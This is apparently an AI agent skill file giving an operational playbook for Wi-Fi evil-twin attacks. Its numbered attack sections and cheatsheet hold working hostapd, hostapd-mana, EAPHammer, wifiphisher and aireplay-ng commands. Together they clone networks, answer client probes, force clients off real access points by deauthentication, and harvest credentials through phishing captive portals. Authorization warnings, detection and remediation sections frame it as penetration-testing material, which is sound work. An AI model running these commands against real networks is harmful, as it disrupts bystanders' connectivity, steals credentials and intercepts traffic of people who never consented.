---
name: godmode-evil-twin
description: "Rogue-AP and evil-twin attacks for authorized wireless assessments: stand up a look-alike AP (hostapd/hostapd-mana/eaphammer/wifiphisher), run KARMA and MANA to answer clients' probe requests, use the Known Beacons attack to broadcast a dictionary of likely SSIDs, drive deauth-assisted client migration from the real AP to yours, and harvest credentials via captive portals or upstream MITM. Covers open/OWE network cloning, PSK-handshake and WPA3 transition downgrade capture, PMF constraints, and karma/mana selective probe responses. Load for rogue AP, evil twin, captive-portal phishing, KARMA/MANA, or forcing clients onto your AP."
version: "1.2.0"
last_verified: "2026-12-25"
category: wireless
surface: "Wi-Fi clients / rogue access point"
severity: critical
difficulty: advanced
triggers:
  - "evil twin"
  - "rogue ap"
  - "karma attack"
  - "mana attack"
  - "known beacons"
  - "captive portal phishing"
  - "wifiphisher"
  - "fake access point"
  - "client migration deauth"
tags:
  - wireless
  - evil-twin
  - rogue-ap
  - karma
  - mana
  - captive-portal
  - mitm
mitre:
  - T1557.004
  - T1557
  - T1598
  - T1040
  - T1498.001
capec:
  - CAPEC-94
  - CAPEC-505
  - CAPEC-611
cwe:
  - CWE-300
  - CWE-290
  - CWE-295
  - CWE-1390
tools:
  - hostapd-mana
  - eaphammer
  - wifiphisher
  - hostapd
  - dnsmasq
prerequisites:
  - godmode-rules-of-engagement
  - godmode-wifi-recon
related:
  - godmode-wifi
  - godmode-wpa-enterprise
  - godmode-wpa3-sae
  - godmode-wpa2-psk
authorization: required
sources:
  - title: "SpecterOps — Modern Wireless Tradecraft Pt II: MANA and Known Beacon Attacks"
    url: "https://specterops.io/blog/2019/11/04/modern-wireless-tradecraft-pt-ii-mana-and-known-beacon-attacks/"
    date: "2019-11"
    kind: research
  - title: "SpecterOps — Modern Wireless Attacks Pt I: Basic Rogue AP Theory"
    url: "https://specterops.io/blog/2019/08/21/modern-wireless-attacks-pt-i-basic-rogue-ap-theory/"
    date: "2019-08"
    kind: research
  - title: "wifiphisher — rogue AP framework"
    url: "https://github.com/wifiphisher/wifiphisher"
    kind: tool
  - title: "sensepost — hostapd-mana (MANA/Loud MANA/Known Beacons)"
    url: "https://github.com/sensepost/hostapd-mana"
    kind: tool
  - title: "eaphammer — rogue AP / evil twin"
    url: "https://github.com/s0lst1c3/eaphammer"
    kind: tool
  - title: "Wikipedia — Evil twin (wireless networks)"
    url: "https://en.wikipedia.org/wiki/Evil_twin_(wireless_networks)"
    kind: research
  - title: "HackTricks — Pentesting Wifi (Evil Twin / KARMA)"
    url: "https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-wifi"
    kind: research
  - title: "hostapd-mana sample config (MANA options)"
    url: "https://github.com/sensepost/hostapd-mana/blob/master/hostapd/hostapd.conf"
    kind: tool
  - title: "EAPHammer CLI (--known-beacons, --known-ssids-file)"
    url: "https://github.com/s0lst1c3/eaphammer/blob/master/core/cli.py"
    kind: tool
---

# Evil Twin & Rogue AP — KARMA/MANA, Known Beacons, Captive Portals

An evil twin is a rogue access point that impersonates a network a client trusts. The attack targets the **client**, not the AP: devices eagerly (re)connect to networks in their Preferred Network List, often auto-joining open networks and, if misconfigured, enterprise ones. Once a client associates with your AP you can phish credentials (captive portal), capture handshakes/EAP creds, or MITM its traffic. This is the connective tissue for several other skills — WPA3 downgrade (`godmode-wpa3-sae`) and enterprise RADIUS cred capture (`godmode-wpa-enterprise`) are both delivered via a rogue AP.

> **Authorization & RF:** Impersonating an SSID, deauthing clients, and capturing credentials/traffic affect **real users and bystanders** and are legally sensitive (wire-fraud / interception statutes apply in many jurisdictions — note the 2024 prosecution of an in-flight evil-twin operator). Explicit written authorization, a controlled client population, strict data handling, and a tight window are mandatory. Keep TX power low to limit spillover. See `godmode-rules-of-engagement` and `godmode-wifi`.

## Quick Workflow

1. **Recon** (`godmode-wifi-recon`): target SSID(s), channel, clients, security mode, PMF state, and **harvested probe requests** (what clients are asking for).
2. **Pick the lure:**
   - **Directed evil twin** — clone a specific SSID the target uses.
   - **KARMA/MANA** — answer *any* probe, catching clients hunting for known networks.
   - **Known Beacons** — broadcast a dictionary of common SSIDs to attract clients that only send broadcast probes.
3. **Stand up the rogue AP** (hostapd-mana / eaphammer / wifiphisher) matching the target's security (open/OWE/PSK/EAP).
4. **Draw clients** (natural roaming, stronger signal, or permitted deauth-assisted migration).
5. **Harvest:** captive-portal creds, PSK-handshake/EAP creds, or MITM.
6. **Prove impact** and **report** (PMF, validated enterprise auth, client PNL hygiene).

---

## Rogue-AP Theory (what makes a client connect)

A client joins your AP when it believes you're a network it trusts. Levers:
- **SSID match** + **stronger signal** than the real AP (proximity / antenna).
- **Open networks auto-join** silently; many devices keep stale open SSIDs in the PNL.
- **Security match:** for PSK you must either know the PSK or run a downgrade/open clone; for enterprise you exploit weak server-cert validation (`godmode-wpa-enterprise`).
- **Deauth** the real AP to trigger roaming toward your (stronger) twin — *blocked by PMF*.

---

## Attack 1 — Directed Evil Twin (clone a known SSID)

```bash
# minimal open-network evil twin with hostapd + dnsmasq (DHCP/DNS) + captive portal
# /etc/hostapd/rogue.conf
#   interface=wlan0
#   ssid=GuestWiFi
#   channel=6
#   driver=nl80211
#   # (open network; add wpa settings only if cloning a PSK you know)
sudo hostapd rogue.conf &
sudo dnsmasq -C dnsmasq.conf        # hand out DHCP + redirect DNS to the portal
# then serve a captive portal (see Attack 4)
```

For **PSK** targets you can clone as **open** or as **WPA2 to capture the handshake** of clients that try to associate (ties into `godmode-wpa2-psk`), and for **WPA3 transition** you clone as **WPA2-only** to force a downgrade (`godmode-wpa3-sae`).

---

## Attack 2 — KARMA & MANA (answer clients' probes)

**KARMA:** respond to *directed* probe requests — if a device probes for "HomeNet", your AP replies "yes, I'm HomeNet", and the device associates. Modern OSes mostly stopped broadcasting directed probes for saved networks, which is where MANA and Known Beacons come in.

**MANA** (SensePost): an improved KARMA that builds a per-client view of probed SSIDs and responds selectively; **Loud MANA** targets even clients that only send **broadcast** probes by replying with the pooled SSID set.

```bash
# hostapd-mana (SensePost fork) — enable MANA in the config
# /etc/hostapd-mana/mana.conf
#   interface=wlan0
#   ssid=default
#   channel=6
#   enable_mana=1
#   mana_loud=1        # Loud MANA: respond to broadcast-probing clients too
#   mana_wpaout=/tmp/mana.hccapx   # dump any PSK handshakes captured
sudo hostapd-mana mana.conf

# eaphammer wraps this for both open and enterprise rogue APs
./eaphammer -i wlan0 --cloaking full --mana --loud --channel 6   # flags vary by version; check --help
```

---

## Attack 3 — Known Beacons (defeat non-probing clients)

Instead of waiting for probes, **broadcast beacons for a dictionary of likely SSIDs** (common defaults, local businesses, "attwifi", "xfinitywifi", airport/hotel names). A client with any of those in its PNL sees "its" network and auto-joins. Wifiphisher (`-kB`/`--known-beacons`) and EAPHammer (`--known-beacons`) implement it. hostapd-mana itself has **no** known-beacons option: its `mana_ssid_filter_file` is only an allow/deny list (with `mana_ssid_filter_type`) for which probed SSIDs MANA answers, not a list of SSIDs to beacon.

```bash
# EAPHammer: MANA + loud mode + persistent known beacons from an in-scope SSID list
./eaphammer -i wlan0 --essid FreeWiFi --captive-portal --mana --loud \
            --known-beacons --known-ssids-file inscope-ssids.txt     # check ./eaphammer -h on your build
# Wifiphisher: built-in list of popular WLAN names
sudo wifiphisher -aI wlan0 -kB -p firmware-upgrade
# hostapd-mana: restrict which probed SSIDs MANA answers (scope control, not beaconing)
#   mana_ssid_filter_file=/etc/hostapd-mana/inscope.txt
#   mana_ssid_filter_type=1        # 1 = allow-list (default), 0 = deny-list
```

Use a curated, in-scope SSID list — not an indiscriminate mega-dictionary (that's mass targeting and out of our scope).

---

## Attack 4 — Captive Portal Credential Capture (wifiphisher)

Once a client associates with an open rogue AP, redirect all HTTP(S) to a **captive portal** that phishes credentials (Wi-Fi password "re-enter", corporate SSO look-alike, firmware-upgrade page, OAuth prompt). **wifiphisher** automates the whole chain (evil twin + KARMA + deauth + portal templates).

```bash
# wifiphisher: pick a target, auto-deauth, serve a phishing portal
sudo wifiphisher -aI wlan0 -eI wlan1 -p firmware-upgrade
#   -aI : AP interface (rogue AP)   -eI : extra iface for deauth
#   -p  : scenario template (firmware-upgrade / oauth-login / plugin_update / wifi_connect)
# captured creds are written to wifiphisher's log; portal template is customizable
```

**OPSEC/scope:** portals capture **real credentials** — handle per ROE, redact in reports, and never target users outside the authorized population. Impersonating a real brand's login beyond an authorized test is both out of scope and illegal.

---

## Attack 5 — Deauth-Assisted Migration & Upstream MITM

```bash
# nudge clients off the real AP so they roam to your stronger twin (authorization + PMF-off required)
sudo aireplay-ng --deauth 5 -a <REAL_BSSID> -c <CLIENT_MAC> wlan0mon   # targeted, minimal
```

Once clients are on your AP, you can forward to the internet (NAT) and MITM: `sslstrip`-style downgrade is largely dead against HSTS, so focus on **captive-portal creds, DNS manipulation, and capturing cleartext/metadata**. For enterprise creds use `godmode-wpa-enterprise`; for PSK handshakes `godmode-wpa2-psk`.

---

## Current Techniques & Recent CVEs

| Date | Technique | Applies to | Notes |
|---|---|---|---|
| ongoing | **Known Beacons** (SSID-dictionary beaconing) | clients that don't send directed probes | defeats the "modern OS stopped probing" mitigation; wifiphisher/hostapd-mana |
| ongoing | **MANA / Loud MANA** selective + broadcast-probe responses | KARMA-resistant clients | SpecterOps Pt II; hostapd-mana |
| 2024-05 | **SSID Confusion (CVE-2023-52424)** aids luring/VPN auto-off | all clients | victim lured onto same-credential different-SSID twin |
| 2019 | **WPA3 transition downgrade via rogue AP** | WPA3/WPA2 transition SSIDs | clone WPA2-only → capture handshake (`godmode-wpa3-sae`) |
| ongoing | **PMF (802.11w required)** blocks deauth-assisted migration | WPA3 / 6 GHz / hardened WPA2 | rely on natural roaming/signal instead of deauth |

Verify any CVE/version claim against vendor/NVD advisories before reporting.

## Proving Impact (Safe PoC)

- **Association PoC:** show an authorized test client auto-joining your rogue AP (screenshot the client's DHCP lease + the client appearing on your AP) — proves the trust/auto-join flaw without touching bystanders.
- **Credential PoC:** capture a credential from a **designated test account/device**, demonstrate it's valid in scope, then destroy per ROE. Report counts/classes for the broader population rather than harvesting everyone.
- **Non-destructive:** don't block/intercept production traffic beyond what's agreed; tear down the AP after proof.

## Detection / Defender View

- **WIDS/WIPS rogue-AP detection** (Cisco CleanAir, Aruba/Mist, Ekahau, Kismet): same SSID on an unexpected **BSSID/OUI/channel**, abnormal signal from a new location, or an SSID advertised with **weaker RSN** than the legit AP (downgrade tell).
- **KARMA/MANA signatures:** one BSSID responding to probes for **many different SSIDs**, or beaconing a large/unusual SSID set (Known Beacons) — highly anomalous and WIDS-detectable.
- **Deauth** used for migration shows the deauth-flood signature; on **PMF-required** networks, *unprotected* deauths are both ineffective and a loud anomaly.
- **Captive-portal / DNS anomalies:** clients suddenly hitting an internal portal, mass DNS redirection, or TLS cert warnings.
- **Client telemetry/MDM:** unexpected network joins, cert-validation prompts, or VPN auto-disable events (SSID Confusion).

## Remediation

- **Enforce PMF (802.11w = required)** to stop deauth-assisted migration.
- **Client PNL hygiene / MDM:** disable **auto-join for open networks**, remove stale/open SSIDs, and (for enterprise) **pin the RADIUS CA + server name and forbid accepting unknown certs** — this defeats evil-twin enterprise capture (`godmode-wpa-enterprise`).
- **Prefer validated enterprise (EAP-TLS)** or WPA3 over open/PSK for anything sensitive; use **OWE** for guest instead of plain open (still evil-twin-able, but removes passive sniffing).
- **WIPS with rogue-AP containment** + baselining of authorized BSSIDs; alert on KARMA/Known-Beacon patterns.
- **User training + VPN** on untrusted Wi-Fi; beacon protection where supported (mitigates SSID Confusion).
- **Avoid credential reuse across SSIDs/bands** (SSID Confusion).

## Engagement Cheatsheet

```bash
# recon: target SSID/channel/clients + harvested probes + PMF state -> godmode-wifi-recon
# A) directed open evil twin + captive portal
sudo hostapd rogue.conf & sudo dnsmasq -C dnsmasq.conf   # + portal
# B) KARMA/MANA (catch probing clients)
sudo hostapd-mana mana.conf          # enable_mana=1, mana_loud=1, mana_wpaout=...
# C) Known Beacons (catch non-probing clients): EAPHammer --known-beacons --known-ssids-file, or wifiphisher -kB
# D) captive-portal phishing (full chain)
sudo wifiphisher -aI wlan0 -eI wlan1 -p firmware-upgrade
# E) migration (PMF off + authorized): targeted deauth
sudo aireplay-ng --deauth 5 -a <REAL_BSSID> -c <CLIENT> wlan0mon
# enterprise creds -> godmode-wpa-enterprise ; PSK handshake -> godmode-wpa2-psk ; WPA3 downgrade -> godmode-wpa3-sae
```

## Pitfalls & OPSEC

- **You affect real people** — rogue APs and deauth hit bystanders and capture real creds. Keep TX power low, the client population controlled, and stay rigorously in scope; this is among the most legally sensitive wireless techniques.
- **PMF breaks deauth migration** — on WPA3/6 GHz/hardened WPA2, rely on natural roaming and stronger signal, not deauth.
- **Well-managed clients won't auto-join / won't accept the rogue cert** — a "secure" result is a strong finding; report the controls that worked.
- **HTTPS/HSTS defeats classic sslstrip** — focus on captive-portal creds and auto-join behaviour, not TLS downgrade.
- **Known Beacons must use an in-scope SSID list** — indiscriminate mega-dictionaries are mass targeting (out of scope).
- **Two interfaces** are usually needed (one to beacon/serve, one to deauth/scan) — plan hardware.
- Captured credentials → **handle, redact, destroy** per ROE.

## Key References

- ATT&CK: T1557.004 (Evil Twin), T1557 (AiTM), T1598 (Phishing for Information), T1040 (Network Sniffing), T1498.001 (deauth DoS); CWE-300/290/295/1390; CAPEC-94/505/611.
- SpecterOps — Modern Wireless Tradecraft Pt II (MANA / Known Beacons) — https://specterops.io/blog/2019/11/04/modern-wireless-tradecraft-pt-ii-mana-and-known-beacon-attacks/
- SpecterOps — Modern Wireless Attacks Pt I (Rogue AP theory) — https://specterops.io/blog/2019/08/21/modern-wireless-attacks-pt-i-basic-rogue-ap-theory/
- wifiphisher — https://github.com/wifiphisher/wifiphisher
- sensepost — hostapd-mana — https://github.com/sensepost/hostapd-mana
- eaphammer — https://github.com/s0lst1c3/eaphammer
- Evil twin (wireless) — https://en.wikipedia.org/wiki/Evil_twin_(wireless_networks)
- HackTricks — Pentesting Wifi — https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-wifi
- hostapd-mana sample config (MANA options) — https://github.com/sensepost/hostapd-mana/blob/master/hostapd/hostapd.conf
- EAPHammer CLI (--known-beacons, --known-ssids-file) — https://github.com/s0lst1c3/eaphammer/blob/master/core/cli.py
